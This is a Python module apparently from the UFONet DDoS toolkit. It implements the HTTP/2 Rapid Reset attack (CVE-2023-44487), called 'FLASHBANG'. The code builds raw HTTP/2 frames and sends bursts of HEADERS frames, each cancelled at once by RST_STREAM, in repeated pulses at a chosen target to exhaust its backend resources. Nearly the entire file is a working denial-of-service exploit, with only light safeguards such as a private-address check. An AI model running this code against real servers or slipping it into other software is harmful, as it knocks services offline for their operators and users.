#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._http_attack import (
    AttackError,
    MAX_CONCURRENCY,
    AttackStats,
    SocketRegistry,
    bounded_int,
    close_socket,
    effective_concurrency,
    make_tls_context,
    parse_target,
    resolve_target,
)
import socket
import struct

# UFONet HTTP/2 Rapid Reset (FLASHBANG) - CVE-2023-44487
# opens many HEADERS frames then immediately sends RST_STREAM, exhausting backend resources
#
# The historical count-based weapon.  It keeps its original
# "rounds = number of pulses" semantics, but the implementation was rewritten:
# the old one forced CERT_NONE, resolved the hostname a second time (a
# DNS-rebinding window), never closed the socket when the TLS handshake
# failed and had no private/special-target guard.

H2_PREFACE = b'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n'
STREAMS_PER_PULSE = 100


def _h2_frame(payload, ftype, flags, stream_id):
    return struct.pack('>I', len(payload))[1:] + bytes([ftype, flags]) + struct.pack('>I', stream_id & 0x7fffffff) + payload

def _settings_frame(initial_window=65535):
    body = b''
    return _h2_frame(body, 0x04, 0x00, 0)

def _settings_ack():
    return _h2_frame(b'', 0x04, 0x01, 0)

def _headers_frame(stream_id, hpack_block):
    return _h2_frame(hpack_block, 0x01, 0x05, stream_id)

def _rst_stream(stream_id, error_code=8):
    return _h2_frame(struct.pack('>I', error_code), 0x03, 0x00, stream_id)

def _hpack_get_minimal(authority):
    method_get = b'\x82'
    scheme_https = b'\x87'
    path_root = b'\x84'
    name = b'\x41'
    auth_bytes = authority.encode('utf-8')
    auth_len_h = bytes([len(auth_bytes)]) if len(auth_bytes) < 127 else None
    if auth_len_h is None:
        return method_get + scheme_https + path_root
    return method_get + scheme_https + path_root + name + auth_len_h + auth_bytes


def flashbangize(target_host, target_port, rounds, strict_tls=True, address=None,
                 socket_registry=None, stats=None):
    """Fire `rounds` HTTP/2 rapid-reset pulses against one target."""
    n = 0
    total = max(1, int(rounds))
    try:
        ctx = make_tls_context(strict_tls, alpn_protocols=('h2',))
        for x in range(total):
            n += 1
            raw = None
            sock = None
            try:
                raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                raw.settimeout(8)
                raw.connect((address or target_host, target_port))
                if socket_registry is not None:
                    socket_registry.register(raw)
                sock = ctx.wrap_socket(raw, server_hostname=target_host)
                if socket_registry is not None:
                    socket_registry.unregister(raw)
                    socket_registry.register(sock)
                if sock.selected_alpn_protocol() != 'h2':
                    print("[Info] [AI] [FLASHBANG] Pulse ["+str(n)+"] target did not negotiate HTTP/2 -> [PASSING!]")
                    close_socket(sock)
                    sock = None
                    continue
                sock.sendall(H2_PREFACE + _settings_frame() + _settings_ack())
                hpack = _hpack_get_minimal(target_host)
                buf = b''
                for sid in range(1, STREAMS_PER_PULSE * 2, 2):
                    buf += _headers_frame(sid, hpack)
                    buf += _rst_stream(sid)
                sock.sendall(buf)
                if stats is not None:
                    stats.increment("pulses")
                    stats.increment("streams", STREAMS_PER_PULSE)
                print("[Info] [AI] [FLASHBANG] Pulse ["+str(n)+"] fired ["+str(STREAMS_PER_PULSE)+"] HEADERS+RST_STREAM streams -> [HIT!]")
                close_socket(sock)
                sock = None
            except Exception as e:
                print("[Error] [AI] [FLASHBANG] Pulse ["+str(n)+"] failed: " + type(e).__name__)
            finally:
                if sock is not None:
                    if socket_registry is not None:
                        socket_registry.unregister(sock)
                    close_socket(sock)
                elif raw is not None:
                    if socket_registry is not None:
                        socket_registry.unregister(raw)
                    close_socket(raw)
    except Exception:
        print("[Error] [AI] [FLASHBANG] Failing to engage... -> Is still target online? -> [Checking!]")


class RAPIDRESET(object):
    def __init__(self, strict_tls=True, allow_private=False):
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)

    def attacking(self, target, rounds):
        print("[Info] [AI] HTTP/2 Rapid Reset (FLASHBANG) is ready to fire: [", rounds, "pulses ]")
        try:
            parsed = parse_target(target)
            resolved = resolve_target(
                parsed,
                allow_private=getattr(self, 'allow_private', False),
            )
        except AttackError as exc:
            print("[Error] [AI] [FLASHBANG] Invalid target -> [" + str(exc) + "]")
            return
        host = resolved.target.host
        port = resolved.target.port
        address = resolved.addresses[0][3]
        total = max(1, int(rounds))
        concurrency = effective_concurrency(
            bounded_int(total, 'rounds', 1, MAX_CONCURRENCY))
        socket_registry = SocketRegistry()
        stats = AttackStats()
        flashbangize(
            host,
            port,
            total,
            strict_tls=getattr(self, 'strict_tls', True),
            address=address,
            socket_registry=socket_registry,
            stats=stats,
        )
        socket_registry.close_all()
        print("[Info] [AI] [FLASHBANG] Complete: pulses=" + str(stats.get("pulses")))
